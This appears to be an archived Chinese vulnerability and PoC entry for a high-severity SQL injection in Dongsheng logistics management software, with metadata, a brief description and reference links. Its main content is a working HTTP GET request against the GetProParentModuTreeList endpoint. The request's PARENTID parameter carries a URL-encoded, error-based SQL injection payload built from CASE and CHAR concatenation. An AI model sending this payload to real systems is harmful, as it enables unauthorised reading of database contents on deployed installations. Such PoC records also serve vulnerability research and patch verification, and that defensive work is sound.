---
title: 东胜物流管理软件 GetProParentModuTreeList 存在SQL注入漏洞.docx
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2025-12-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10523.html
biupoc_url: https://poc.biu.life/ti/P7EA9iN3rOKQWWG_Ji5mwQR-cCqAlHDxK_yE0rCkRgtgztYZh_d-I0v_KR_WJOcxAQU536BcLbT3kqQBH0ek3NP_O3TvR3QMDO5FwXi9rNMfKkE5wxLHmWJrqLpi-PS4c2S5rrV48g
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/dongsheng-MsBaseInfo-GetProParentModuTreeList-sqli.html
- https://www.gm7.org/archives/37536
- https://cn-sec.com/archives/2844856.html
- https://www.ddpoc.com/DVB-2024-7238.html
- https://github.com/admin772/POC
---

# 东胜物流管理软件 GetProParentModuTreeList 存在SQL注入漏洞.docx

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P7EA9iN3rOKQWWG_Ji5mwQR-cCqAlHDxK_yE0rCkRgtgztYZh_d-I0v_KR_WJOcxAQU536BcLbT3kqQBH0ek3NP_O3TvR3QMDO5FwXi9rNMfKkE5wxLHmWJrqLpi-PS4c2S5rrV48g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-12-22
- **PoC 状态**：Public

## 描述

青岛东胜伟业软件有限公司东胜物流软件存在SQL注入漏洞，攻击者可利用漏洞获取数据库敏感信息。 攻击者可通过构造恶意请求获取数据库敏感信息。

## PoC

```http
GET /MvcShipping/MsBaseInfo/GetProParentModuTreeList?PARENTID=%27+AND+4757+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%2898%29%2BCHAR%28122%29%2BCHAR%28120%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%284757%3D4757%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28106%29%2BCHAR%28113%29%29%29+AND+%27KJaG%27%3D%27KJaG HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_东胜物流管理软件-getproparentmodutreelist-存在sql注入漏洞-docx.http`](../../pocs/2025/2025_东胜物流管理软件-getproparentmodutreelist-存在sql注入漏洞-docx.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10523.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/dongsheng-MsBaseInfo-GetProParentModuTreeList-sqli.html
- https://www.gm7.org/archives/37536
- https://cn-sec.com/archives/2844856.html
- https://www.ddpoc.com/DVB-2024-7238.html
- https://github.com/admin772/POC
